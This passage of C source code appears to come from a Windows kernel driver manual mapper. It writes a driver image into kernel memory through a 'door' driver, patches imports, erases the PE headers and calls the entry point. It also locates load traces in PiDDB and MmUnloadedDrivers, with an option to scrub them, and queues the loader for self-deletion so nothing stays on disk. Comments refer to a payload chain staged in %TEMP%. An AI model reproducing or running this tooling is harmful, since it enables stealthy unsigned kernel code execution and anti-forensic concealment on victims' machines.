           g_ObProcess == 0xFFFFFFFFFFFFFFFF inside ObDereferenceObject and the
           machine went down with 0x50 PAGE_FAULT_IN_NONPAGED_AREA. Clearing
           SizeOfImage first makes the loaded image identical to the file. */
        {
            u32 zeroed = 0;
            u8 zeros[0x1000];
            memset(zeros, 0, sizeof(zeros));
            while (zeroed < image.sizeOfImage) {
                u32 chunk = image.sizeOfImage - zeroed;
                if (chunk > sizeof(zeros)) chunk = (u32)sizeof(zeros);
                if (WriteKernel(pool + zeroed, zeros, chunk) != chunk) {
                    DoorClose(&door);
                    return 11;
                }
                zeroed += chunk;
            }
        }

        written = WriteKernel(pool, image.data, image.sizeOfHeaders);
        total = written;

        if (written != image.sizeOfHeaders) { DoorClose(&door); return 11; }

        for (index = 0; index < image.sections; ++index) {
            IMAGE_SECTION_HEADER *section = SectionOf(&image, index);
            u32 rawSize = section->SizeOfRawData;

            if (rawSize == 0 || section->PointerToRawData == 0) continue;

            written = WriteKernel(pool + section->VirtualAddress,
                                  image.data + section->PointerToRawData, rawSize);
            if (written != rawSize) { DoorClose(&door); return 12; }
            total += written;
        }
        Out("      %u bytes\n", total);
    }

    /* 4. imports */
    Out("\n[4/6] imports\n");
    if (!PatchImports(pool, &image)) { DoorClose(&door); return 13; }

    /* 5. headers */
    Out("\n[5/6] headers\n");
    {
        /* One whole page, chunked: SizeOfHeaders is read from the file, not
           assumed, and a partial clear leaves the section table visible. */
        u8 zeros[0x1000];
        u32 cleared = 0;
        memset(zeros, 0, sizeof(zeros));
        while (cleared < image.sizeOfHeaders) {
            u32 chunk = image.sizeOfHeaders - cleared;
            if (chunk > sizeof(zeros)) chunk = (u32)sizeof(zeros);
            if (WriteKernel(pool + cleared, zeros, chunk) != chunk) break;
            cleared += chunk;
        }
        Out("      0x%X bytes cleared\n", cleared);
    }

    /* 6. enter */
    if (doCall) {
        Out("\n[6/6] entry\n");
        {
            u64 result = 0;

            if (!CallKernel(pool + image.entryPoint, 0, 0, 0, &result)) {
                DoorClose(&door);
                return 14;
            }
            Out("      DriverEntry returned 0x%llX\n", result);
        }
    }

    /* Trace scan, read-only, while the door is still open.

       Every load through NtLoadDriver leaves the service name in two kernel
       lists: PiDDB (built at load) and MmUnloadedDrivers (appended at unload).
       Both are undocumented arrays that move between builds, so guessing their
       layout and writing into them is how a loader turns a forensic trace into
       a bugcheck. This finds the name instead - by scanning the kernel image for
       the exact wide string of this run - and reports where it lives. That is
       the part that can be verified without a live test; the write comes after
       the offsets are known, not before. */
    if (traceScan) {
        Out("\n[*] trace\n");
        if (!ScanTraces(door.serviceName, g_ntBase, traceScrub)) {
            Out("    nothing found (name was not written, or the scan missed)\n");
        }
    }

    if (!keepDoor) DoorClose(&door);

    Out("\n[+] image  0x%016llX\n", pool);
    Out("[+] entry  0x%016llX\n", pool + image.entryPoint);
    if (g_suffix[0]) {
        Out("[+] device " DEVICE_BASE "%s\n", g_suffix);
    }

    Out("\n[*] device\n");
    {
        wchar_t devicePath[160];
        char    full[160];

        snprintf(full, sizeof(full), DEVICE_BASE "%s", g_suffix);
        MultiByteToWideChar(CP_ACP, 0, full, -1, devicePath, 160);

        HANDLE device = CreateFileW(devicePath, GENERIC_READ | GENERIC_WRITE,
                                    0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (device != INVALID_HANDLE_VALUE) {
            Out("    [+] " DEVICE_BASE "%s opened\n", g_suffix);
            CloseHandle(device);
        }
        else {
            Out("    [-] " DEVICE_BASE "%s not available: %lu\n", g_suffix, GetLastError());
        }
    }

    free(image.data);

    /* Self-erase.

       The door leaves nothing behind - its service key is gone, its file is
       overwritten with junk and deleted, and the driver it loaded is unloaded -
       but the mapper itself would still be sitting on disk for anyone who looks.
       Focus leaves the whole chain in %TEMP%\focus_offline: start.bat, the
       mapper, both blobs and the payload, all readable after the session.

       The mapped driver is already in the kernel and does not need this file any
       more, so the loader removes itself. `MOVEFILE_DELAY_UNTIL_REBOOT` is used
       because Windows refuses to delete a running image; the entry costs one
       registry value and the file is gone at the next boot. `--keep-self` skips
       it while developing. */
    if (!keepSelf) {
        WCHAR self[MAX_PATH];
        DWORD n = GetModuleFileNameW(NULL, self, MAX_PATH);
        if (n > 0 && n < MAX_PATH) {
            if (MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT)) {
                Out("[+] loader queued for deletion at next boot\n");
            }
        }
        /* The temp copy of the payload and the door's file are already wiped by
           DoorClose; anything else this run wrote lives in the door's name. */
        DeleteFileW(IMG_FILE);
    }

    return 0;
}
